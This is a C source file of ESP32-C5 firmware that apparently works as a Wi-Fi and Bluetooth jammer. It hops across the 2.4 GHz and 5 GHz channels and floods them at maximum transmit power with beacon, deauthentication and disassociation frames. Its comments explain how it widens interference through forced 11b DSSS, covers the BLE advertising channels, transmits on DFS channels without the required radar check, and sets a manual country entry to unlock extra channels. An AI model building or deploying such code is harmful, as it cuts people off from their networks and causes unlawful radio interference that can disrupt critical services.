#include "jammer.h"

#include <string.h>

#include "config.h"
#include "frames.h"

#include "esp_check.h"
#include "esp_event.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "nvs_flash.h"

#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"
#include "freertos/task.h"

static const char *TAG = "jammer";

/* 2.4 GHz: all 13 ETSI channels; channel 14 is JP-only and not exposed by the C5 driver. */
static const uint8_t k_ch_2g[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13};

/* 5 GHz UNII-1 through UNII-3. 52-144 are DFS; the C5 transmits on them without CAC. */
static const uint8_t k_ch_5g[] = {
    36, 40, 44, 48, 52, 56, 60, 64,
    100, 104, 108, 112, 116, 120, 124, 128,
    132, 136, 140, 144, 149, 153, 157, 161, 165,
};

/* One dwell position in the transmit plan. */
typedef struct {
    uint8_t            primary;
    wifi_second_chan_t second;
    uint16_t           dwell_ms; /* 0 = burst mode, move on after `burst` frames */
    uint8_t            burst;    /* frames per visit when dwell_ms is 0 */
} hop_step_t;

#define PLAN_MAX 32

/*
 * The C5 radio is 11ax, and an 11ax interface only accepts WIFI_BW_HT20, so
 * there is no HT40 carrier to park here. The wide footprint comes from the
 * protocol instead: forcing 11b makes every raw frame a DSSS transmission,
 * whose main lobe is ~22 MHz wide - wider than a 20 MHz OFDM frame and ~4x its
 * airtime. Three of those carriers parked on 1 / 6 / 11 tile 2401-2473 with
 * overlap, which is every 2.4 GHz channel anyone actually uses.
 */
static const uint8_t k_wide_ch[] = {1, 6, 11};

/*
 * BLE advertising sits on three channels: 37 = 2402, 38 = 2426, 39 = 2480 MHz.
 * A 22 MHz DSSS carrier on wifi 1 / 6 / 13 spans 2401-2482, so all three
 * advertising channels are covered by the parked carriers. The 2 MHz data grid
 * follows at the shortest dwell.
 */
static const uint8_t k_ble_adv_ch[] = {1, 6, 13};

#define WIDE_MIN_DWELL_MS 300
#define BLE_ADV_DWELL_MS  400
#define BLE_DATA_DWELL_MS 10

/* Frames per visit in burst mode (all-band): one retune, a handful of frames,
 * straight to the next channel. */
#define ALLBAND_BURST_2G   4
#define ALLBAND_BURST_5G   2

#define FRAMES_PER_BURST 6

static SemaphoreHandle_t s_cfg_lock;
static SemaphoreHandle_t s_stopped;
static TaskHandle_t s_task;
static volatile bool s_running;
static jammer_cfg_t s_cfg;
static volatile uint32_t s_frames;
static volatile uint16_t s_deauths;
static volatile uint8_t s_cur_channel;
static volatile uint8_t s_applied_band;
static volatile uint8_t s_last_err;

/* Drop every frame: the radio is here to transmit, not to receive. Null body on
 * purpose — no frame ever reaches the stack while jamming. */
static void promisc_drop(void *buf, wifi_promiscuous_pkt_type_t type)
{
    (void)buf;
    (void)type;
}

static jammer_cfg_t snapshot(void)
{
    jammer_cfg_t c;
    xSemaphoreTake(s_cfg_lock, portMAX_DELAY);
    c = s_cfg;
    xSemaphoreGive(s_cfg_lock);
    return c;
}

/*
 * Manual country entry, 1..13, 20 dBm ceiling. Without it the default "01"
 * world-safe entry stops at channel 11 and esp_wifi_set_channel(12/13) fails,
 * so the top of the band went untouched.
 */
static esp_err_t apply_country(void)
{
    wifi_country_t country = {
        .cc = "01",
        .schan = 1,
        .nchan = JAM_COUNTRY_NCHAN,
        .max_tx_power = JAM_COUNTRY_POWER,
        .policy = WIFI_COUNTRY_POLICY_MANUAL,
        /* 0 = follow local regulatory rules for 5 GHz. */
        .wifi_5g_channel_mask = 0,
    };
    esp_err_t err = esp_wifi_set_country(&country);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "country refused: %s", esp_err_to_name(err));
        s_last_err = (uint8_t)err;
    }
    return err;
}

/*
 * Pin the PA at the top rung every time the band or the config changes: a band
 * switch reloads the PHY and drops anything set before it, and a half-restored
 * power setting is the difference between a jammer and a beacon.
 */
static void apply_tx_power(void)
{
    esp_err_t err = esp_wifi_set_max_tx_power(JAM_TX_POWER);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "tx power %d refused: %s", JAM_TX_POWER, esp_err_to_name(err));
        s_last_err = (uint8_t)err;
    }
    int8_t got = 0;
    if (esp_wifi_get_max_tx_power(&got) == ESP_OK) {
        ESP_LOGI(TAG, "tx power set %d read back %d (0.25 dBm units)", JAM_TX_POWER, got);
    }
}

/*
 * 11b-only in 2.4 GHz: every raw frame leaves as DSSS with a ~22 MHz main
 * lobe, so one frame cuts across the channels either side of it. 5 GHz keeps
 * 11a (its lowest OFDM rung), where a fixed 20 MHz carrier is all the band
 * allows anyway.
 */
static void apply_protocol(uint8_t band)
{
    wifi_protocols_t p = {
        .ghz_2g = (uint16_t)(band == JAMMER_BAND_2G ? WIFI_PROTOCOL_11B
                                                   : (WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G)),
        .ghz_5g = WIFI_PROTOCOL_11A,
    };
    esp_err_t err = esp_wifi_set_protocols(WIFI_IF_STA, &p);
    if (err != ESP_OK) {
        ESP_LOGW(TAG, "protocols refused: %s", esp_err_to_name(err));
        s_last_err = (uint8_t)err;
    }
}

/* 20 MHz on both bands: HT40 is not an option on an 11ax interface, and asking
 * for it only produces a refusal to log. */
static esp_err_t set_width_ht20(void)
{
    wifi_bandwidths_t bw = {
        .ghz_2g = WIFI_BW_HT20,
        .ghz_5g = WIFI_BW_HT20,
    };
    return esp_wifi_set_bandwidths(WIFI_IF_STA, &bw);
}

static esp_err_t apply_band(uint8_t band)
{
    wifi_band_mode_t mode = (band == JAMMER_BAND_5G) ? WIFI_BAND_MODE_5G_ONLY
                                                     : WIFI_BAND_MODE_2G_ONLY;
    /* C5 is single-band per radio: switching bands drops the current channel. */
    esp_err_t err = esp_wifi_set_band_mode(mode);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "band mode %d refused: %s", band, esp_err_to_name(err));
        s_last_err = (uint8_t)err;
        return err;
    }
    s_applied_band = band;
    return ESP_OK;
}

/*
 * A band switch is three settings, not one: band mode, then the protocol that
 * decides the frame's spectral shape, then the PA ceiling. Doing all three in
 * one place is what keeps the radio out of a half-configured state where the
 * band says 5 GHz but the rate, width or power still belong to 2.4 GHz.
 */
static esp_err_t enter_band(uint8_t band)
{
    esp_err_t err = apply_band(band);
    if (err != ESP_OK) {
        return err;
    }
    apply_protocol(band);
    set_width_ht20();
    apply_tx_power();
    return ESP_OK;
}

static void blast(uint8_t channel, uint8_t mode, uint32_t *seq)
{
    uint8_t frame[FRAME_MAX_LEN];
    int len;

    if (mode != JAMMER_MODE_DEAUTH) {
        len = frame_beacon(frame, sizeof(frame), channel, (*seq)++);
        /* en_sys_seq false: the frame keeps the sequence we wrote. Nothing is
         * associated, so the driver has no system sequence to impose. */
        if (len > 0 && esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false) == ESP_OK) {
            s_frames++;
        }
    }

    if (mode != JAMMER_MODE_BEACON) {
        len = frame_deauth(frame, sizeof(frame), (*seq)++);
        if (len > 0 && esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false) == ESP_OK) {
            s_frames++;
            if (s_deauths != 0xFFFF) {
                s_deauths++;
            }
        }

        len = frame_disassoc(frame, sizeof(frame), (*seq)++);
        if (len > 0 && esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false) == ESP_OK) {
            s_frames++;
        }
    }
}

static size_t push_step(hop_step_t *plan, size_t n, uint8_t channel, uint16_t dwell_ms,
                        uint8_t burst)
{
    if (n >= PLAN_MAX) {
        return n;
    }
    plan[n].primary = channel;
    plan[n].second = WIFI_SECOND_CHAN_NONE;
    plan[n].dwell_ms = dwell_ms;
    plan[n].burst = burst;
    return n + 1;
}

/* Expands a config into the sequence of carriers to visit. */
static size_t build_plan(const jammer_cfg_t *cfg, hop_step_t *plan)
{
    size_t n = 0;

    if (cfg->channel) {
        return push_step(plan, n, cfg->channel, cfg->hop_ms, 0);
    }

    if (cfg->band == JAMMER_BAND_5G) {
        for (size_t i = 0; i < sizeof(k_ch_5g) / sizeof(k_ch_5g[0]); i++) {
            uint16_t dwell = (cfg->mode == JAMMER_MODE_ALLBAND) ? 0 : cfg->hop_ms;
            uint8_t burst = (cfg->mode == JAMMER_MODE_ALLBAND) ? ALLBAND_BURST_5G : 0;
            n = push_step(plan, n, k_ch_5g[i], dwell, burst);
        }
        return n;
    }

    if (cfg->mode == JAMMER_MODE_WIDE) {
        uint16_t dwell = cfg->hop_ms < WIDE_MIN_DWELL_MS ? WIDE_MIN_DWELL_MS : cfg->hop_ms;
        for (size_t i = 0; i < sizeof(k_wide_ch); i++) {
            n = push_step(plan, n, k_wide_ch[i], dwell, 0);
        }
        return n;
    }

    if (cfg->mode == JAMMER_MODE_BLE) {
        for (size_t i = 0; i < sizeof(k_ble_adv_ch); i++) {
            n = push_step(plan, n, k_ble_adv_ch[i], BLE_ADV_DWELL_MS, 0);
        }
        for (size_t i = 0; i < sizeof(k_ch_2g) && n < PLAN_MAX; i++) {
            n = push_step(plan, n, k_ch_2g[i], BLE_DATA_DWELL_MS, 0);
        }
        return n;
    }

    /* Hop, and the all-band sweep: same channels, but the visit length counts
     * frames instead of milliseconds, so a full sweep costs the retunes plus a
     * few frames rather than one dwell per channel. */
    uint16_t dwell = (cfg->mode == JAMMER_MODE_ALLBAND) ? 0 : cfg->hop_ms;
    uint8_t burst = (cfg->mode == JAMMER_MODE_ALLBAND) ? ALLBAND_BURST_2G : 0;
    for (size_t i = 0; i < sizeof(k_ch_2g) && n < PLAN_MAX; i++) {
        n = push_step(plan, n, k_ch_2g[i], dwell, burst);
    }
    return n;
}

/* Leaves the radio on a quiet channel with receive off; called once the loop
 * has exited so a stop never parks the PA on a live channel. */
static void radio_quiet(void)
{
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
    s_cur_channel = 0;
}

static bool cfg_changed(const jammer_cfg_t *a, const jammer_cfg_t *b)
{
    return a->band != b->band || a->mode != b->mode || a->channel != b->channel ||
           a->hop_ms != b->hop_ms;
}

static void jam_task(void *arg)
{
    (void)arg;
    jammer_cfg_t cfg = snapshot();
    uint8_t band = cfg.band;

    hop_step_t plan[PLAN_MAX];
    size_t nplan = 0;
    size_t idx = 0;
    uint32_t seq = 0;

    if (enter_band(band) != ESP_OK) {
        s_running = false;
    }
    nplan = build_plan(&cfg, plan);

    while (s_running && nplan > 0) {
        const hop_step_t *st = &plan[idx % nplan];
        idx++;

        esp_err_t err = esp_wifi_set_channel(st->primary, st->second);
        if (err != ESP_OK) {
            /* Some secondary placements are refused (the spec allows above only
             * on ch1-7). Fall back to the primary alone rather than stall. */
            err = esp_wifi_set_channel(st->primary, WIFI_SECOND_CHAN_NONE);
        }
        if (err != ESP_OK) {
            s_last_err = (uint8_t)err; /* not valid in this band; keep moving */
        } else {
            s_cur_channel = st->primary;
        }

        bool restart = false;
        if (st->dwell_ms) {
            int64_t deadline = esp_timer_get_time() + (int64_t)st->dwell_ms * 1000;
            do {
                for (int i = 0; i < FRAMES_PER_BURST && s_running; i++) {
                    blast(st->primary, cfg.mode, &seq);
                }
                vTaskDelay(1); /* 1 kHz tick: yield to IDLE and the link task */
                /* Live re-read: a band, mode, channel or dwell change lands
                 * within one burst instead of at the end of the dwell window. */
                jammer_cfg_t probe = snapshot();
                if (cfg_changed(&probe, &cfg)) {
                    restart = true;
                    break;
                }
            } while (s_running && esp_timer_get_time() < deadline);
        } else {
            for (uint8_t i = 0; i < st->burst && s_running; i++) {
                blast(st->primary, cfg.mode, &seq);
            }
            vTaskDelay(1);
            jammer_cfg_t probe = snapshot();
            restart = (cfg_changed(&probe, &cfg));
        }
        if (!s_running) {
            break;
        }

        jammer_cfg_t next = restart ? snapshot() : cfg;
        if (next.band != band) {
            if (enter_band(next.band) != ESP_OK) {
                s_running = false;
                break;
            }
            band = next.band;
        }
        if (cfg_changed(&next, &cfg)) {
            cfg = next;
            band = cfg.band;
            idx = 0;
            nplan = build_plan(&cfg, plan);
            if (nplan == 0) {
                s_running = false;
                break;
            }
        }
    }

    radio_quiet();
    s_running = false;
    s_task = NULL;
    xSemaphoreGive(s_stopped);
    vTaskDelete(NULL);
}

esp_err_t jammer_init(void)
{
    s_cfg_lock = xSemaphoreCreateMutex();
    s_stopped = xSemaphoreCreateBinary();
    ESP_RETURN_ON_FALSE(s_cfg_lock && s_stopped, ESP_ERR_NO_MEM, TAG, "sem");

    s_cfg.band = JAM_DEFAULT_BAND;
    s_cfg.mode = JAM_DEFAULT_MODE;
    s_cfg.channel = JAM_DEFAULT_CHANNEL;
    s_cfg.hop_ms = JAM_DEFAULT_HOP_MS;

    esp_err_t err = nvs_flash_init();
    if (err == ESP_ERR_NVS_NO_FREE_PAGES || err == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_RETURN_ON_ERROR(nvs_flash_erase(), TAG, "nvs erase");
        err = nvs_flash_init();
    }
    ESP_RETURN_ON_ERROR(err, TAG, "nvs init");

    ESP_ERROR_CHECK(esp_netif_init());
    ESP_ERROR_CHECK(esp_event_loop_create_default());

    wifi_init_config_t ic = WIFI_INIT_CONFIG_DEFAULT();
    ESP_ERROR_CHECK(esp_wifi_init(&ic));
    ESP_ERROR_CHECK(esp_wifi_set_storage(WIFI_STORAGE_RAM));
    /* Country before start: the entry selects the PHY init data and the allowed
     * channel range, and ch12/ch13 are refused without it. */
    apply_country();
    ESP_ERROR_CHECK(esp_wifi_set_mode(WIFI_MODE_STA));
    apply_protocol(JAMMER_BAND_2G);
    ESP_ERROR_CHECK(esp_wifi_start());
    ESP_ERROR_CHECK(esp_wifi_set_ps(WIFI_PS_NONE));
    set_width_ht20();
    apply_tx_power();

    wifi_promiscuous_filter_t filter = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_CTRL |
                       WIFI_PROMIS_FILTER_MASK_DATA,
    };
    ESP_ERROR_CHECK(esp_wifi_set_promiscuous_filter(&filter));
    ESP_ERROR_CHECK(esp_wifi_set_promiscuous_rx_cb(promisc_drop));
    /* Promiscuous on with no interface started would fail; STA is already up. */
    ESP_ERROR_CHECK(esp_wifi_set_promiscuous(true));

    ESP_LOGI(TAG, "wifi up, band=%d mode=%d", s_applied_band, s_cfg.mode);
    return ESP_OK;
}

esp_err_t jammer_start(const jammer_cfg_t *cfg)
{
    ESP_RETURN_ON_FALSE(cfg, ESP_ERR_INVALID_ARG, TAG, "cfg");
    if (cfg->band > JAMMER_BAND_5G || cfg->mode > JAMMER_MODE_MAX) {
        return ESP_ERR_INVALID_ARG;
    }

    jammer_stop();
    /* A task that exited on its own already posted the stop token; drain it so
     * the next jammer_stop() waits on the task it actually started. */
    while (xSemaphoreTake(s_stopped, 0) == pdTRUE) {
    }

    xSemaphoreTake(s_cfg_lock, portMAX_DELAY);
    s_cfg = *cfg;
    if (s_cfg.hop_ms < JAM_MIN_HOP_MS) {
        s_cfg.hop_ms = JAM_MIN_HOP_MS;
    }
    if (s_cfg.hop_ms > JAM_MAX_HOP_MS) {
        s_cfg.hop_ms = JAM_MAX_HOP_MS;
    }
    xSemaphoreGive(s_cfg_lock);

    s_frames = 0;
    s_deauths = 0;
    s_last_err = 0;
    s_running = true;
    /* jammer_stop() turns receive off; every start turns it back on so the
     * radio is in the same shape whichever way it was last used. */
    esp_err_t perr = esp_wifi_set_promiscuous(true);
    if (perr != ESP_OK) {
        ESP_LOGW(TAG, "promiscuous refused: %s", esp_err_to_name(perr));
    }

    BaseType_t ok = xTaskCreate(jam_task, "jam", 4096, NULL, 5, &s_task);
    if (ok != pdPASS) {
        s_running = false;
        s_task = NULL;
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t jammer_stop(void)
{
    if (!s_task) {
        s_running = false;
        return ESP_OK;
    }
    s_running = false;
    if (xSemaphoreTake(s_stopped, pdMS_TO_TICKS(3000)) != pdTRUE) {
        /* Frames are bounded and the loop is short; a timeout here means the
         * radio driver wedged, so the handle is dropped rather than force-killed. */
        ESP_LOGW(TAG, "jam task did not join in 3 s");
        return ESP_ERR_TIMEOUT;
    }
    return ESP_OK;
}

bool jammer_is_running(void)
{
    return s_running && s_task;
}

jammer_stats_t jammer_get_stats(void)
{
    jammer_stats_t st = {
        .frames = s_frames,
        .deauths = s_deauths,
        .channel = s_cur_channel,
        .band = s_applied_band,
        .running = jammer_is_running() ? 1 : 0,
        .last_err = s_last_err,
    };
    return st;
}
